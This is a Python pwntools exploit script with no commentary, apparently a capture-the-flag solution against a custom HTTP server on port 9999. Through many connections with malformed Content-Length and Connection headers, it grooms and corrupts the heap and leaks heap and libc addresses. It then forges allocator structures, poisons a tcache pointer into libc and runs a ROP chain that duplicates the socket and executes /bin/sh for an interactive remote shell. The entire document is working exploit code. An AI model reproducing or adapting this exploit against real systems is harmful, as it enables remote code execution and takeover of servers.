#!/usr/bin/env python3
from pwn import *
import time

#context.log_level = 'error'
context.arch = 'amd64'

libc = ELF('./libc.so.6')

def conn():
    if args.REMOTE:
        p = remote('172.17.0.2', 9999)
    else:
        p = remote('localhost', 9999)
    return p

def send_req(p, data, headers, datalen=-2, timeout=.1):
    if datalen == -2:
        datalen = len(data)

    p.send(b'POST . HTTP/1.1\r\n')
    p.send(f'Content-Length: {datalen}\r\n'.encode())
    for key, val in headers.items():
        p.send(key.encode() + b': ' + val.encode() + b'\r\n')
    p.send(b'\r\n')
    p.send(data)
    time.sleep(timeout)

p1 = [0] * 8
p2 = [0] * 8
p3 = [0] * 8
p4 = [0] * 8
p5 = [0] * 8
p6 = [0] * 8
p7 = [0] * 8
p8 = [0] * 8
p9 = [0] * 8
p10 = [0] * 8



for i in range(7, 0, -1):
    p1[i] = conn()
    time.sleep(.1)
for i in range(8):
    p2[i] = conn()
    time.sleep(.1)
for i in range(8):
    p3[i] = conn()
    time.sleep(.1)
for i in range(8):
    p4[i] = conn()
    time.sleep(.1)
for i in range(8):
    p5[i] = conn()
    time.sleep(.1)
for i in range(8):
    p6[i] = conn()
    time.sleep(.1)
for i in range(8):
    p7[i] = conn()
    time.sleep(.1)
for i in range(8):
    p8[i] = conn()
    time.sleep(.1)

time.sleep(3)

for i in range(7, 0, -1):
    #p1[i] = conn()
    send_req(p1[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)

for i in range(8):
    #p2[i] = conn()
    send_req(p2[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)


#p3[0] = conn()
send_req(p3[0], b'', {'Connection': 'keep-alivf'}, -1)
#p3[1] = conn()
send_req(p3[1], b'B' * 0x10, {'Connection': 'keep-alive'}, 0x30)
for i in range(2, 8):
    #p3[i] = conn()
    send_req(p3[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)

#p4[0] = conn()
send_req(p4[0], b'C' * 0x10, {'Connection': 'keep-alive'}, 0x30)
for i in range(1, 8):
    #p4[i] = conn()
    send_req(p4[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)

for i in range(8):
    #p5[i] = conn()
    send_req(p5[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)

for i in range(8):
    #p6[i] = conn()
    send_req(p6[i], b'', {'Connection': 'keep-alivf'}, -1)
    #time.sleep(0.1)

time.sleep(2)
#time.sleep(5.5)

payload = p64(0) * 2 + p64(0x1a0) + p64(0x34)
p4[1].send(payload)

p2[1].close()
payload = p64(0) * 3 + p64(0x1a1)
p1[1].send(payload)
p5[1].close()

#p7[1] = conn()
send_req(p7[0], b'', {'Connection': 'keep-alivf'}, -1)
send_req(p7[1], b'', {'Connection': 'keep-alivf', 'B': 'A', 'B' * 10: 'asdf-asdff', 'C' * 10: 'asdf-asdff'}, 0x8)

payload = p64(0) * 3 + p64(0x35)
p4[1].send(payload)
#p1[1].send(p64(0) * 41 + p64(0xe5))
p3[1].send(p64(0x25) * (0x20 // 8))
p3[1].recvline()
p3[1].recvline()
p3[1].recvline()
p3[1].recvline()
heap_addr = u64(p3[1].recvn(8)) - 0x38
print('heap_addr ->', hex(heap_addr))


payload = p64(0) * 2 + p64(0x1a0) + p64(0x30)
p5[0].send(payload)
p3[0].close()

payload = p64(0) * 3 + p64(0x1a1)
p2[0].send(payload)

p6[0].close()

for i in range(2, 8):
    if i != 3:
        send_req(p7[i], b'', {'Connection': 'keep-alivf'}, -1)
    else:
        p7[i].send(b'POST . HTTP/1.1\r\n')
        p7[i].send(b'Connection: keep-alivf\r\n')

send_req(p8[0], b'', {'Connection': 'keep-alivf', 'B': 'A', 'B' * 10: 'asdf-asdff', 'C' * 10: 'asdf-asdff'}, 0x137)
p4[0].send(p64(0x121) * (0x20 // 8))
#p4[0].interactive()
p4[0].recvline()
p4[0].recvline()
p4[0].recvline()
p4[0].recvline()
libc_addr = u64(p4[0].recvn(8)) - 0x1e3c88
libc.address = libc_addr
print('libc_addr ->', hex(libc_addr))

t1, t2, t3, t4 = (conn(), conn(), conn(), conn())
p1[4].close()
p2[4].close()

CURR_HEAP = 0x20387
EXPAND_HEAP = 0x1000
p1[4] = conn()
p1[4].send(b'POST . HTTP/1.1\r\n')
p1[4].send(b'Content-Length: -1\r\n')
i = 0
while CURR_HEAP + 0xc79 + 0x21000 <= 0x4000000:
    if i % 1000 == 0:
        print('i', i)
    p1[4].send(b'B' * 0xff0 + b': A\r\n')
    CURR_HEAP += EXPAND_HEAP
    i += 1

time.sleep(3)
p2[4] = conn()
send_req(p2[4], b'', {'D' * 0x7e: 'A'}, -1)

p1[4].send(b'\r\n')

av_addr = heap_addr + 0x8000030
top_addr = heap_addr + 0x8000ba0

payload = b'F' * (0x810 - 0x20) + p64(heap_addr + 0x8000030) + p64(0) + p64(0x21000)  * 2
payload += p64(0x1000) + p64(0) + p32(0) + p32(2) + p64(top_addr) + p64(0)
ptr = av_addr + 8
for i in range(127):
    payload += p64(ptr) * 2
    ptr += 0x10
payload += p64(0) * 2 + p64(heap_addr - 0x4000030) + p64(0) + p64(7) + p64(0xffffffffffffffff) + p64(0xffffffffffffffff)
p1[4].send(payload)

sz1_chk = libc.sym['mp_'] + 128 - top_addr + 0x120
sz2_chk = sz1_chk - 0x100
payload = p64(0) * 3 + p64(0x35) + p64(0) * 5 + p64(sz1_chk + 0x100 + 0x110 + 0x1)
p6[3].send(payload)
#p6[3].close()

p7[3].send(f'Content-Length: {sz1_chk - 9 - 0x40}\r\n'.encode())
p7[3].send(b'\r\n')

payload = p64(0) * 3 + p64(0x31) + b'F' * (0x810 - 0x20) + p64(heap_addr + 0x8000030) + p64(0) + p64(0x21000)  * 2
payload += p64(0x1000) + p64(0) + p32(0) + p32(2) + p64(top_addr + 0x50) + p64(0)
p2[4].send(payload)
p7[3].close()

p7[3] = conn()
p7[3].send(b'POST . HTTP/1.1\r\n')
p7[3].send(f'Content-Length: {sz2_chk - 9 - 0x40}\r\n'.encode())
p7[3].send(b'\r\n')
p7[3].send(b'GGGG')

p1[2].close()
p2[2].close()
p3[2].close()
p3[2] = conn()
send_req(p3[2], b'HHHH', {'A': 'A', 'B': 'B', 'C': 'C', 'D': 'D'}, -1)
p3[2].close()
p3[2] = conn()
target = libc_addr + 0x1e3000 + 0x180
payload = p64(0) * 3 + p64(0x21) + p64(target ^ (heap_addr - 0x3ffeaa0 >> 12))
send_req(p3[2], payload, {'A': 'A'}, -1)
p3[2].close()

p3[2] = conn()

push_rdi_pop_rsp_lea_rsi_rdi_48_mov_rdi_rax_mov_rcx_rcx_18_jmp_rcx = 0x0014b21d
pop_rsi_r15_rbp = 0x00188257
pop_rdi = 0x0015f730
ret = pop_rdi + 1
pop_rsi = 0x0015fc80
pop_rdx = 0x0003f4f2
pop_rax = 0x0015fa80
syscall = 0x00169223

payload = p64(push_rdi_pop_rsp_lea_rsi_rdi_48_mov_rdi_rax_mov_rcx_rcx_18_jmp_rcx + libc_addr)
#payload = p64(0xbabadedadeadbeef) * 48
payload = payload[:-1]
#pause()
send_req(p3[2], payload, {'A': 'A', 'B': 'B', 'C': 'C'}, -1)
rop_addr = heap_addr + 0x14000c00
payload = p64(0) * 3 + p64(0x1001) + p64(pop_rsi_r15_rbp + libc_addr) + p64(0) * 2 + p64(ret + libc_addr)
payload += p64(pop_rdi + libc_addr) + p64(4) + p64(pop_rsi + libc_addr) + p64(0)
payload += p64(libc.sym['dup2'])
payload += p64(pop_rdi + libc_addr) + p64(4) + p64(pop_rsi + libc_addr) + p64(1)
payload += p64(libc.sym['dup2'])
payload += p64(pop_rdi + libc_addr) + p64(rop_addr+0x200) + p64(pop_rsi + libc_addr) + p64(0)
payload += p64(pop_rdx + libc_addr) + p64(0) + p64(pop_rax + libc_addr) + p64(0x3b) + p64(syscall + libc_addr)
payload = payload.ljust(0x220, b'\x00')
payload += b'/bin/sh\x00'
pause()
p7[7].send(payload)
p7[7].close()
p1[7].interactive()

while True:
    pass

